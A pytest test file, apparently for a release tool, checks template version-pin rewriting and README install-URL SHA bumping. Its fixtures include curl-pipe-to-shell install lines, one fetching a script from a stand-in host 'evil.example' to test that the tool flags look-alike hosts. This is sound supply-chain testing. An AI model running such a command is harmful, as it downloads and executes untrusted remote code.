    ops = _fault_ops(passthrough=[["uv", "lock"]])

    with pytest.raises(ReleaseError, match="uv lock failed"):
        Phase2VersionBump(info, "0.2.0", dry_run=False, ops=ops).run()

    captured = capfd.readouterr()
    assert "failed to resolve dependencies for punt-kit" in captured.err


# --- phase 2 template pin rewrite ---


def _rewrite_pins(info: ProjectInfo, version: str, *, dry_run: bool) -> list[_Path]:
    """Run the live ``ReleaseProject.rewrite_template_pins`` Phase 2 calls."""

    ops = _fault_ops()
    return ReleaseProject(info, ops=ops).rewrite_template_pins(
        PinTarget(version, dry_run=dry_run)
    )


# The pin pattern matches Punt Labs package names.
_OWN_PKG = "punt-test-pkg"


def _use_punt_prefixed_name(root: Path) -> None:
    """Rename the fixture project's pyproject.toml package to ``_OWN_PKG``."""
    pyproject_path = root / "pyproject.toml"
    content = pyproject_path.read_text()
    new_content = content.replace('name = "test-pkg"', f'name = "{_OWN_PKG}"', 1)
    pyproject_path.write_text(new_content)


def _write_template_pin(root: Path, rel_path: str, lines: str) -> Path:
    """Write a bundled-template YAML fixture at ``rel_path`` under ``root``."""
    path = root / rel_path
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(lines)
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", f"add {rel_path}"], cwd=d)
    _git(["fetch", "origin"], cwd=d)
    return path


def test_template_pin_rewritten(tmp_path: Path) -> None:
    """A self-referential 'uvx --from <own-pkg>==X.Y.Z' pin is bumped."""
    root = _make_release_project(tmp_path)
    _use_punt_prefixed_name(root)
    template = _write_template_pin(
        root,
        "src/test_pkg/data/notify.yml",
        f"steps:\n  - run: uvx --from {_OWN_PKG}==0.1.0 test-cli --user wall\n",
    )

    info = detect(root)
    _phase2_version_bump(info, "0.2.0", dry_run=False)

    assert f"uvx --from {_OWN_PKG}==0.2.0" in template.read_text()

    # Same commit as the rest of the version bump.
    committed = _commit_files(root)
    assert "src/test_pkg/data/notify.yml" in committed
    assert "pyproject.toml" in committed


def test_template_pin_idempotent(tmp_path: Path) -> None:
    """Re-running the bump with the same version is a no-op."""
    root = _make_release_project(tmp_path)
    _use_punt_prefixed_name(root)
    template = _write_template_pin(
        root,
        "src/test_pkg/data/notify.yml",
        f"steps:\n  - run: uvx --from {_OWN_PKG}==0.1.0 test-cli --user wall\n",
    )

    info = detect(root)
    _phase2_version_bump(info, "0.2.0", dry_run=False)
    after_first = template.read_text()

    changed = _rewrite_pins(info, "0.2.0", dry_run=False)

    assert changed == []
    assert template.read_text() == after_first


def test_template_pin_dry_run_no_changes(tmp_path: Path) -> None:
    """Dry run reports the rewrite but does not modify the file."""
    root = _make_release_project(tmp_path)
    _use_punt_prefixed_name(root)
    template = _write_template_pin(
        root,
        "src/test_pkg/data/notify.yml",
        f"steps:\n  - run: uvx --from {_OWN_PKG}==0.1.0 test-cli --user wall\n",
    )

    info = detect(root)
    changed = _rewrite_pins(info, "0.2.0", dry_run=True)

    assert changed == [template]
    assert f"uvx --from {_OWN_PKG}==0.1.0" in template.read_text()


def test_template_pin_unrelated_package_untouched(tmp_path: Path) -> None:
    """Pins for other punt-* packages are never rewritten — supply-chain guarantee."""
    root = _make_release_project(tmp_path)
    _use_punt_prefixed_name(root)
    template = _write_template_pin(
        root,
        "src/test_pkg/data/notify.yml",
        f"steps:\n"
        f"  - run: uvx --from {_OWN_PKG}==0.1.0 test-cli --user wall\n"
        "  - run: uvx --from punt-other==9.9.9 other --do-thing\n",
    )

    info = detect(root)
    _phase2_version_bump(info, "0.2.0", dry_run=False)

    content = template.read_text()
    assert f"uvx --from {_OWN_PKG}==0.2.0" in content
    assert "uvx --from punt-other==9.9.9" in content


_DEPLOYED_WORKFLOW_BODY = (
    f"steps:\n  - run: uvx --from {_OWN_PKG}==0.1.0 test-cli --user wall\n"
    "  - run: uvx --from punt-other==9.9.9 other --do-thing\n"
)


def test_template_pin_phase2_leaves_deployed_github_workflow_alone(
    tmp_path: Path,
) -> None:
    """Phase 2 runs pre-publish: it must not bump a deployed workflow pin.

    A release that fails between the phase 2 merge and the PyPI publish would
    otherwise leave main's deployed failure notifier pinned to a version PyPI
    does not have.
    """
    root = _make_release_project(tmp_path)
    _use_punt_prefixed_name(root)
    yml = _write_template_pin(
        root, ".github/workflows/notify.yml", _DEPLOYED_WORKFLOW_BODY
    )
    yaml_ = _write_template_pin(
        root, ".github/workflows/deploy.yaml", _DEPLOYED_WORKFLOW_BODY
    )

    info = detect(root)
    _phase2_version_bump(info, "0.2.0", dry_run=False)

    for path in (yml, yaml_):
        assert path.read_text() == _DEPLOYED_WORKFLOW_BODY


def test_phase9_bumps_deployed_github_workflow_pin_post_publish(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Phase 9 (after PyPI publish) bumps the own-pkg pin in .yml and .yaml.

    A foreign punt-* pin in the same file is left untouched, and the bump
    lands as a commit on the post-release branch.
    """
    root = _make_release_project(tmp_path)
    _use_punt_prefixed_name(root)
    d = str(root)
    plugin_json = root / ".claude-plugin" / "plugin.json"
    plugin_json.write_text(
        json.dumps({"name": "test-dev", "version": "0.2.0"}, indent=2) + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "dev/released HEAD"], cwd=d)
    yml = _write_template_pin(
        root, ".github/workflows/notify.yml", _DEPLOYED_WORKFLOW_BODY
    )
    yaml_ = _write_template_pin(
        root, ".github/workflows/deploy.yaml", _DEPLOYED_WORKFLOW_BODY
    )
    base_head = subprocess.run(
        ["git", "rev-parse", "HEAD"], cwd=d, capture_output=True, text=True, check=True
    ).stdout.strip()

    def fake_pr_merge(**_kwargs: object) -> str:
        return "abc1234"

    monkeypatch.setattr(release, "_pr_merge", fake_pr_merge)

    info = detect(root)
    _phase9_post_release(info, "0.2.0", dry_run=False)

    for path in (yml, yaml_):
        content = path.read_text()
        assert f"uvx --from {_OWN_PKG}==0.2.0" in content
        assert "uvx --from punt-other==9.9.9" in content
    log = subprocess.run(
        ["git", "log", "--format=%s", f"{base_head}..HEAD"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.splitlines()
    assert log == [f"chore: pin deployed workflows to {_OWN_PKG} v0.2.0"], log


def test_template_pin_multiple_files_rewritten(tmp_path: Path) -> None:
    """Every matching template file is rewritten in one pass."""
    root = _make_release_project(tmp_path)
    _use_punt_prefixed_name(root)
    first = _write_template_pin(
        root,
        "src/test_pkg/data/notify.yml",
        f"steps:\n  - run: uvx --from {_OWN_PKG}==0.1.0 test-cli --user wall\n",
    )
    second = _write_template_pin(
        root,
        "plugin/workflows/deploy.yaml",
        f"steps:\n  - run: uvx --from {_OWN_PKG}==0.1.0 test-cli --deploy\n",
    )

    info = detect(root)
    _phase2_version_bump(info, "0.2.0", dry_run=False)

    assert f"uvx --from {_OWN_PKG}==0.2.0" in first.read_text()
    assert f"uvx --from {_OWN_PKG}==0.2.0" in second.read_text()


def test_template_pin_normalizes_separator_and_case(tmp_path: Path) -> None:
    """A pin spelled with underscores/case still matches the hyphenated name.

    PyPI treats ``-``, ``_``, and ``.`` as equivalent separators and names as
    case-insensitive (PEP 503) — a template pin written as ``punt_test_pkg``
    must still be recognized as the same package as ``punt-test-pkg``.
    """
    root = _make_release_project(tmp_path)
    _use_punt_prefixed_name(root)
    underscored = _OWN_PKG.replace("-", "_")
    template = _write_template_pin(
        root,
        "src/test_pkg/data/notify.yml",
        f"steps:\n  - run: uvx --from {underscored}==0.1.0 test-cli --user wall\n",
    )

    info = detect(root)
    _phase2_version_bump(info, "0.2.0", dry_run=False)

    assert f"uvx --from {_OWN_PKG}==0.2.0" in template.read_text()


def test_template_pin_plugin_only_strips_dev_suffix(tmp_path: Path) -> None:
    """The plugin-only fallback name still matches once the dev suffix is gone.

    Phase 2 runs before phase 4's dev-to-prod plugin swap, so a plugin-only
    project's manifest ``name`` on disk at phase 2 time is still the dev
    shell (e.g. ``punt-widget-dev``), not the production name a bundled
    template pins against (``punt-widget``). Without stripping the ``-dev``
    suffix, the equality check would never match and the pin would stay
    stale forever.
    """
    root = _make_language_none_plugin_project(tmp_path)
    (root / ".claude-plugin" / "plugin.json").write_text(
        json.dumps({"name": "punt-widget-dev", "version": "0.1.0"}, indent=2) + "\n"
    )
    template = _write_template_pin(
        root,
        "plugin/workflows/notify.yml",
        "steps:\n  - run: uvx --from punt-widget==0.1.0 widget --user wall\n",
    )

    info = detect(root)
    _phase2_version_bump(info, "0.2.0", dry_run=False)

    assert "uvx --from punt-widget==0.2.0" in template.read_text()


def test_template_pin_missing_template_dir_not_an_error(tmp_path: Path) -> None:
    """No src/**/data or plugin/**/*.yml files present is not an error."""
    root = _make_release_project(tmp_path)

    info = detect(root)

    changed = _rewrite_pins(info, "0.2.0", dry_run=False)

    assert changed == []


def test_phase9_post_release_does_not_bump_readme(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Phase 9 leaves README alone — Phase 4 owns the README pin.

    Regression guard: phase 4 guarantees the README is already current by
    the time phase 9 runs, so phase 9's job is the dev restore only.
    """

    root = _make_release_project(tmp_path)
    d = str(root)

    # A stale SHA that ReadmeShaPin.bump would rewrite if Phase 9 called it.
    stale_readme = (
        "# proj\n\n```bash\n"
        "curl -fsSL https://raw.githubusercontent.com/"
        "punt-labs/proj/deadbeef/install.sh | sh\n"
        "```\n"
    )
    (root / "README.md").write_text(stale_readme)
    # Plugin already at "just-released" HEAD state: dev name, released
    # version. Phase 9's restore_done precondition requires both — see
    # release.py:_phase9_post_release.
    plugin_json = root / ".claude-plugin" / "plugin.json"
    plugin_json.write_text(
        json.dumps({"name": "test-dev", "version": "0.2.0"}, indent=2) + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "stale readme, dev/released HEAD"], cwd=d)

    def _unreachable(*_args: object, **_kwargs: object) -> None:
        raise AssertionError("phase 9 must not call ReadmeShaPin.bump")

    monkeypatch.setattr(ReadmeShaPin, "bump", _unreachable)

    def fake_pr_merge(**_kwargs: object) -> str:
        raise AssertionError("phase 9 has nothing to land — _pr_merge must not run")

    monkeypatch.setattr(release, "_pr_merge", fake_pr_merge)

    info = detect(root)
    _phase9_post_release(info, "0.2.0", dry_run=False)

    assert (root / "README.md").read_text() == stale_readme


def test_land_readme_sha_pin_commit_excludes_untracked(tmp_path: Path) -> None:
    """The README-SHA-pin commit stages only README.md, not stray files."""

    root = _make_release_project(tmp_path)
    d = str(root)

    # README with a URL matching the repo directory name so the SHA bump fires
    (root / "README.md").write_text(
        "# proj\n\n```bash\n"
        "curl -fsSL https://raw.githubusercontent.com/"
        "punt-labs/proj/abc1234/install.sh | sh\n"
        "```\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "matching readme"], cwd=d)

    (root / "stray-transcript.jsonl").write_text("{}\n")

    def fake_pr_merge(**_kwargs: object) -> str:
        return "abc1234"

    _readme_pin(detect(root)).land(
        "0.2.0",
        dry_run=False,
        merge=fake_pr_merge,
        resolve_repo=lambda _root: "punt-labs/proj",
    )

    committed = _commit_files(root)
    assert committed == ["README.md"]
    assert (root / "stray-transcript.jsonl").exists()


# --- README install SHA bump (ReadmeShaPin.bump, reached via Phase 4) ---


def _readme_pin(
    info: ProjectInfo, ops: FaultInjectingOps | None = None
) -> ReadmeShaPin:
    """A ``ReadmeShaPin`` whose skips go to its own recorder."""
    ops = ops or _fault_ops()
    return ReadmeShaPin(info, ops=ops, skips=SkipRecorder(ops=ops))


def _bump_readme_pin(info: ProjectInfo, version: str, *, dry_run: bool) -> None:
    """Run the live ``ReadmeShaPin.bump`` that ``ReadmeShaPin.land`` calls."""
    _readme_pin(info).bump(
        version, dry_run=dry_run, resolve_repo=lambda _root: "punt-labs/proj"
    )


def test_bump_readme_install_sha_replaces_sha(tmp_path: Path) -> None:
    """SHA-pinned install URLs in README are updated to the tag SHA."""
    root = _make_release_project(tmp_path)
    d = str(root)

    # Rewrite README with SHA-pinned URL using the directory name (proj)
    (root / "README.md").write_text(
        "# proj\n\n```bash\n"
        "curl -fsSL https://raw.githubusercontent.com/"
        "punt-labs/proj/abc1234/install.sh | sh\n"
        "```\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "sha-pinned readme"], cwd=d)

    # Create a tag so git rev-parse works
    _git(["tag", "v0.2.0"], cwd=d)

    info = detect(root)
    _bump_readme_pin(info, "0.2.0", dry_run=False)

    readme_content = (root / "README.md").read_text()
    # Old SHA should be gone
    assert "abc1234" not in readme_content
    # New SHA should be the commit that last touched install.sh
    result = subprocess.run(
        ["git", "log", "-1", "--format=%h", "--", "install.sh"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    )
    expected_sha = result.stdout.strip()
    assert f"{expected_sha}/install.sh" in readme_content


def test_recognizer_reads_back_exactly_the_pin_bump_writes(tmp_path: Path) -> None:
    """The recognizer Phase 11 reads with must find the pin a real bump() writes.

    bump() and Phase 11 share one ``InstallUrlRecognizer``; this drives an
    actual bump() and reads the result back, so a divergence between what is
    written and what is recognized fails here instead of Phase 11 passing a
    stale README because the read-back quietly stopped matching.
    """
    root = _make_release_project(tmp_path)
    d = str(root)

    (root / "README.md").write_text(
        "# proj\n\n```bash\n"
        "curl -fsSL https://raw.githubusercontent.com/"
        "punt-labs/proj/abc1234/install.sh | sh\n"
        "```\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "sha-pinned readme"], cwd=d)
    _git(["tag", "v0.2.0"], cwd=d)

    info = detect(root)
    _bump_readme_pin(info, "0.2.0", dry_run=False)

    readme_content = (root / "README.md").read_text()
    expected_sha = _git_out(["log", "-1", "--format=%h", "--", "install.sh"], cwd=d)

    found, has_untrusted = InstallUrlRecognizer("punt-labs", "proj").classify(
        readme_content
    )
    assert found == [expected_sha]
    assert has_untrusted is False


def test_bump_readme_install_sha_replaces_version_tag(tmp_path: Path) -> None:
    """Version-tagged install URLs in README are replaced with SHA."""
    root = _make_release_project(tmp_path)
    d = str(root)

    # Rewrite README with version-tag URL using directory name (proj)
    (root / "README.md").write_text(
        "# proj\n\n```bash\n"
        "curl -fsSL https://raw.githubusercontent.com/"
        "punt-labs/proj/v0.1.0/install.sh | sh\n"
        "```\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "version-tag readme"], cwd=d)
    _git(["tag", "v0.2.0"], cwd=d)

    info = detect(root)
    _bump_readme_pin(info, "0.2.0", dry_run=False)

    readme_content = (root / "README.md").read_text()
    assert "v0.1.0" not in readme_content
    # New SHA should be the commit that last touched install.sh
    result = subprocess.run(
        ["git", "log", "-1", "--format=%h", "--", "install.sh"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    )
    expected_sha = result.stdout.strip()
    assert f"{expected_sha}/install.sh" in readme_content


def _readme_with_install_url(slug: str) -> str:
    return (
        "# proj\n\n```bash\n"
        f"curl -fsSL https://raw.githubusercontent.com/{slug}/abc1234/install.sh"
        " | sh\n```\n"
    )


def _readme_with_urls(*urls: str) -> str:
    snippets = "".join(f"curl -fsSL {url} | sh\n" for url in urls)
    return f"# proj\n\n```bash\n{snippets}```\n"


def _pin_url(slug: str, segment: str = "abc1234", filename: str = "install.sh") -> str:
    return f"https://raw.githubusercontent.com/{slug}/{segment}/{filename}"


def _current_install_sha(root: Path) -> str:
    return _git_out(["log", "-1", "--format=%h", "--", "install.sh"], cwd=str(root))


def _bump_with_slug(root: Path, slug: str | None, *, dry_run: bool = False) -> bool:
    """Run the live ``ReadmeShaPin.bump`` with a fixed repo slug."""
    return (
        _readme_pin(detect(root))
        .bump("0.2.0", dry_run=dry_run, resolve_repo=lambda _root: slug)
        .changed
    )


def test_bump_with_an_unresolved_remote_skips_instead_of_guessing_a_slug(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """No github.com remote: the README is left alone and the skip is recorded."""
    root = _make_release_project(tmp_path)
    readme = _readme_with_install_url("punt-labs/proj")
    (root / "README.md").write_text(readme)
    ops = _fault_ops()
    skips = SkipRecorder(ops=ops)

    result = ReadmeShaPin(detect(root), ops=ops, skips=skips).bump(
        "0.2.0", dry_run=False, resolve_repo=lambda _root: None
    )

    assert (root / "README.md").read_text() == readme
    assert (result.changed, len(result.stale)) == (False, 1)
    assert "README pin not updated: no github.com origin" in _flat(
        capsys.readouterr().out
    )
    assert any("README pin not updated" in notice for notice in skips.drain())


def test_bump_with_a_malformed_remote_names_it_and_skips(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """The release's own resolver raises on a bad remote; the skip names it."""
    root = _make_release_project(tmp_path)
    _git(["remote", "set-url", "origin", "https://github.com/proj"], cwd=str(root))
    readme = _readme_with_install_url("punt-labs/proj")
    (root / "README.md").write_text(readme)
    ops = _fault_ops()

    def resolve_repo(path: Path) -> str | None:
        return GithubRepo(path, ops=ops).slug_text()

    result = _readme_pin(detect(root)).bump(
        "0.2.0", dry_run=True, resolve_repo=resolve_repo
    )

    out = _flat(capsys.readouterr().out)
    assert "README pin not updated: not an owner/repo slug: 'proj'" in out
    assert (root / "README.md").read_text() == readme
    assert result.stale


@pytest.mark.parametrize(
    ("readme_slug", "resolved_slug"),
    [
        pytest.param("punt-labs/PROJ", "punt-labs/proj", id="repo-case-differs"),
        pytest.param("PUNT-LABS/proj", "punt-labs/proj", id="owner-case-differs"),
        pytest.param("punt-labs/proj", "punt-labs/proj/", id="trailing-slash-slug"),
        pytest.param("punt-labs/proj", "/punt-labs/proj", id="leading-slash-slug"),
        pytest.param("punt-labs/proj", " punt-labs/proj/ ", id="padded-slug"),
    ],
)
def test_bump_rewrites_pin_regardless_of_case_or_slug_slashes(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    readme_slug: str,
    resolved_slug: str,
) -> None:
    """GitHub routes owner/repo case-insensitively, so a differently-cased pin
    is still this repo's pin: rewritten, and never reported as another owner."""
    root = _make_release_project(tmp_path)
    (root / "README.md").write_text(_readme_with_install_url(readme_slug))

    changed = _bump_with_slug(root, resolved_slug)

    readme = (root / "README.md").read_text()
    assert f"{readme_slug}/{_current_install_sha(root)}/install.sh" in readme
    assert changed is True
    assert "WARNING" not in capsys.readouterr().out


@pytest.mark.parametrize(
    ("old_segment", "filename"),
    [
        pytest.param("v1.2.3-rc.1", "install.sh", id="prerelease-tag"),
        pytest.param("V0.1.0", "install.sh", id="uppercase-v-tag"),
        pytest.param("abc1234", "install.SH", id="uppercase-filename"),
    ],
)
def test_bump_rewrites_every_pin_shape_the_recognizer_trusts(
    tmp_path: Path, old_segment: str, filename: str
) -> None:
    root = _make_release_project(tmp_path)
    (root / "README.md").write_text(
        _readme_with_urls(_pin_url("punt-labs/proj", old_segment, filename))
    )

    _bump_with_slug(root, "punt-labs/proj")

    sha = _current_install_sha(root)
    assert (root / "README.md").read_text() == _readme_with_urls(
        _pin_url("punt-labs/proj", sha, filename)
    )


def test_bump_slug_without_owner_is_skipped_not_guessed(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A slug that is not owner/repo must not crash the split or be replaced."""
    root = _make_release_project(tmp_path)
    readme = _readme_with_install_url("punt-labs/proj")
    (root / "README.md").write_text(readme)

    _bump_with_slug(root, "proj")

    out = _flat(capsys.readouterr().out)
    assert "README pin not updated: not an owner/repo slug: 'proj'" in out
    assert (root / "README.md").read_text() == readme


def test_bump_warns_naming_a_second_stale_pin_under_another_owner(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """One matching pin must not silence the warning about a second, stale one."""
    root = _make_release_project(tmp_path)
    other = _pin_url("other-org/proj")
    (root / "README.md").write_text(
        _readme_with_urls(_pin_url("punt-labs/proj"), other)
    )

    _bump_with_slug(root, "punt-labs/proj")

    readme = (root / "README.md").read_text()
    assert other in readme
    assert other in _flat(capsys.readouterr().out)


def test_bump_warns_when_a_pin_only_resolves_after_percent_decoding(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A pin bump cannot rewrite in place is reported by its URL, not skipped."""
    root = _make_release_project(tmp_path)
    encoded = _pin_url("punt-labs/%70roj")
    readme = _readme_with_urls(encoded)
    (root / "README.md").write_text(readme)

    changed = _bump_with_slug(root, "punt-labs/proj")

    assert (root / "README.md").read_text() == readme
    assert changed is False
    assert "abc1234" in _flat(capsys.readouterr().out)


def test_bump_warns_about_a_look_alike_host_and_leaves_it_alone(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _make_release_project(tmp_path)
    evil = "https://evil.example/punt-labs/proj/abc1234/install.sh"
    readme = _readme_with_urls(evil)
    (root / "README.md").write_text(readme)

    _bump_with_slug(root, "punt-labs/proj")

    assert (root / "README.md").read_text() == readme
    assert evil in _flat(capsys.readouterr().out)


def test_bump_warns_when_no_install_url_matches_slug(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Install URLs present but none rewritten means a stale pin — say so."""
    root = _make_release_project(tmp_path)
    readme = _readme_with_install_url("other-org/proj")
    (root / "README.md").write_text(readme)

    _bump_with_slug(root, "punt-labs/proj")

    assert _pin_url("other-org/proj") in _flat(capsys.readouterr().out)
    assert (root / "README.md").read_text() == readme


@pytest.mark.parametrize(
    "snippet",
    [
        pytest.param("./install.sh", id="relative-script"),
        pytest.param("bash scripts/install.sh", id="repo-script-path"),
        pytest.param(
            "curl -fsSL https://raw.githubusercontent.com/punt-labs/proj/main/"
            "install.sh | sh",
            id="unpinned-url",
        ),
        pytest.param(
            "curl -fsSL https://raw.githubusercontent.com/other-org/other-tool/"
            "abc1234/install.sh | sh",
            id="other-repo-url",
        ),
    ],
)
def test_bump_does_not_warn_about_install_references_it_does_not_pin(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], snippet: str
) -> None:
    """Only a pinned URL for this repo name under another owner is a stale pin."""
    root = _make_release_project(tmp_path)
    readme = f"# proj\n\n```bash\n{snippet}\n```\n"
    (root / "README.md").write_text(readme)

    changed = _bump_with_slug(root, "punt-labs/proj", dry_run=True)

    assert changed is False
    assert "WARNING" not in capsys.readouterr().out
    assert (root / "README.md").read_text() == readme


def test_bump_reports_no_change_when_the_pin_is_current(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A README that already pins the current SHA is not rewritten or warned about."""
    root = _make_release_project(tmp_path)
    readme = _readme_with_urls(_pin_url("punt-labs/proj", _current_install_sha(root)))
    (root / "README.md").write_text(readme)

    changed = _bump_with_slug(root, "punt-labs/proj")

    assert changed is False
    assert "WARNING" not in capsys.readouterr().out
    assert (root / "README.md").read_text() == readme


def test_land_dry_run_previews_readme_rewrite_without_writing(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """land(dry_run=True) previews the rewrite and touches nothing."""
    root = _make_release_project(tmp_path)
    readme = _readme_with_install_url("punt-labs/proj")
    (root / "README.md").write_text(readme)
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "pinned readme"], cwd=str(root))
    branch_before = _git_out(["branch", "--show-current"], cwd=str(root))

    def _no_merge(**_kwargs: object) -> str:
        raise AssertionError("a dry run must not merge")

    _readme_pin(detect(root)).land(
        "0.2.0",
        dry_run=True,
        merge=_no_merge,
        resolve_repo=lambda _root: "punt-labs/proj",
    )

    out = _flat(capsys.readouterr().out)
    assert f"README.md: install URLs → {_current_install_sha(root)} (v0.2.0)" in out
    assert "git commit" in out
    assert (root / "README.md").read_text() == readme
    assert _git_out(["status", "--porcelain"], cwd=str(root)) == ""
    assert _git_out(["branch", "--list", "release-readme-pin/*"], cwd=str(root)) == ""
    assert _git_out(["branch", "--show-current"], cwd=str(root)) == branch_before


def test_land_dry_run_says_so_when_the_readme_is_already_current(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A dry run previews no commit or merge for a README that needs none."""
    root = _make_release_project(tmp_path)
    (root / "README.md").write_text(
        _readme_with_urls(_pin_url("punt-labs/proj", _current_install_sha(root)))
    )
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "current readme"], cwd=str(root))

    def _no_merge(**_kwargs: object) -> str:
        raise AssertionError("a dry run must not merge")

    _readme_pin(detect(root)).land(
        "0.2.0",
        dry_run=True,
        merge=_no_merge,
        resolve_repo=lambda _root: "punt-labs/proj",
    )

    out = _flat(capsys.readouterr().out)
    assert "README already pins the current install SHA" in out
    assert "git commit" not in out
    assert "merge(branch=" not in out


def test_bump_readme_install_sha_dry_run_no_changes(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Dry run reports the rewrite it would make and does not modify README."""
    root = _make_release_project(tmp_path)
    d = str(root)

    # Use a URL that matches the repo name (proj) so dry-run is exercised
    (root / "README.md").write_text(
        "# proj\n\n```bash\n"
        "curl -fsSL https://raw.githubusercontent.com/"
        "punt-labs/proj/abc1234/install.sh | sh\n"
        "```\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "matching readme"], cwd=d)

    original = (root / "README.md").read_text()

    info = detect(root)
    _bump_readme_pin(info, "0.2.0", dry_run=True)

    sha = _current_install_sha(root)
    assert f"README.md: install URLs → {sha} (v0.2.0)" in _flat(capsys.readouterr().out)
    assert (root / "README.md").read_text() == original


def test_bump_readme_install_sha_tag_on_different_commit(tmp_path: Path) -> None:
    """Tag on later commit: SHA pins to install.sh commit, not tag."""
    root = _make_release_project(tmp_path)
    d = str(root)

    # Rewrite README with SHA-pinned URL
    (root / "README.md").write_text(
        "# proj\n\n```bash\n"
        "curl -fsSL https://raw.githubusercontent.com/"
        "punt-labs/proj/abc1234/install.sh | sh\n"
        "```\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "sha-pinned readme"], cwd=d)

    # Record the SHA of the commit that last touched install.sh
    result = subprocess.run(
        ["git", "log", "-1", "--format=%h", "--", "install.sh"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    )
    install_sh_sha = result.stdout.strip()

    # Create a "prepare plugin" commit that does NOT touch install.sh,
    # then tag it — simulates hybrid release flow where tag != install.sh commit
    (root / "plugin.json").write_text('{"name": "proj", "version": "0.2.0"}')
    _git(["add", "plugin.json"], cwd=d)
    _git(["commit", "-m", "prepare plugin for release"], cwd=d)
    _git(["tag", "v0.2.0"], cwd=d)

    # Verify tag SHA differs from install.sh SHA
    tag_result = subprocess.run(
        ["git", "rev-parse", "--short", "v0.2.0"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    )
    tag_sha = tag_result.stdout.strip()
    assert tag_sha != install_sh_sha, "test setup: tag and install.sh SHAs must differ"

    info = detect(root)
    _bump_readme_pin(info, "0.2.0", dry_run=False)

    readme_content = (root / "README.md").read_text()
    assert f"{install_sh_sha}/install.sh" in readme_content
    assert f"{tag_sha}/install.sh" not in readme_content


# --- dry run integration ---


def test_dry_run_no_side_effects(tmp_path: Path) -> None:
    """Full dry run completes without modifying the project."""
    root = _make_release_project(tmp_path)

    original_pyproject = (root / "pyproject.toml").read_text()
    original_changelog = (root / "CHANGELOG.md").read_text()
    original_install = (root / "install.sh").read_text()

    run_release(str(root), version="0.2.0", dry_run=True)

    assert (root / "pyproject.toml").read_text() == original_pyproject
    assert (root / "CHANGELOG.md").read_text() == original_changelog
    assert (root / "install.sh").read_text() == original_install


# --- Go project support ---


def _project(root: Path) -> ReleaseProject:
    return ReleaseProject(ProjectInfo(root), ops=_fault_ops())


def test_get_latest_tag_version(tmp_path: Path) -> None:
    """Reads latest semver tag from git."""
    root = tmp_path / "go-proj"
    root.mkdir()
    _init_git_repo(root)
    d = str(root)
    _git(["tag", "v0.1.0"], cwd=d)
    _git(["commit", "--allow-empty", "-m", "bump"], cwd=d)
    _git(["tag", "v0.2.0"], cwd=d)

    assert _project(root).latest_tag_version() == "0.2.0"


def test_get_latest_tag_version_no_tags(tmp_path: Path) -> None:
    """Returns 0.0.0 when no tags exist."""
    root = tmp_path / "go-proj"
    root.mkdir()
    _init_git_repo(root)

    assert _project(root).latest_tag_version() == "0.0.0"


# --- _get_project_version ---


def test_get_project_version_plugin_only_reads_plugin_json(tmp_path: Path) -> None:
    """A marketplace-only plugin (no pyproject.toml) reads plugin.json's version."""
    root = _make_language_none_plugin_project(tmp_path)
    info = detect(root)
    assert _get_project_version(info) == "0.1.0"


def test_get_project_version_plugin_only_missing_version_fails(tmp_path: Path) -> None:
    """A plugin.json with no version key still fails loudly, not silently."""
    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)
    plugin_dir = root / ".claude-plugin"
    plugin_dir.mkdir()
    (plugin_dir / "plugin.json").write_text(json.dumps({"name": "test-dev"}) + "\n")
    scripts_dir = root / "scripts"
    scripts_dir.mkdir()
    (scripts_dir / "release-plugin.sh").write_text("#!/usr/bin/env bash\n")
    (scripts_dir / "restore-dev-plugin.sh").write_text("#!/usr/bin/env bash\n")
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "scaffold"], cwd=d)

    info = detect(root)
    with pytest.raises(ReleaseError, match="No version in"):
        _get_project_version(info)


def test_get_project_version_python_unaffected(tmp_path: Path) -> None:
    """The pyproject.toml path is unchanged by the new plugin-only branch."""
    root = _make_release_project(tmp_path)
    info = detect(root)
    assert _get_project_version(info) == "0.1.0"


def test_get_project_version_go_unaffected(tmp_path: Path) -> None:
    """The Go tag path is unchanged by the new plugin-only branch."""

    root = tmp_path / "go-proj"
    root.mkdir()
    _init_git_repo(root)
    _git(["tag", "v1.2.3"], cwd=str(root))

    info = ProjectInfo(root=root, language="go")
    assert _get_project_version(info) == "1.2.3"


# --- Go resume without --version, before the new tag exists ---


def _make_go_project(tmp_path: Path, *, tag: str = "v0.1.0") -> Path:
    """Create a minimal Go project ready for release testing, tagged once."""
    root = tmp_path / "go-proj"
    root.mkdir()
    _init_git_repo(root)
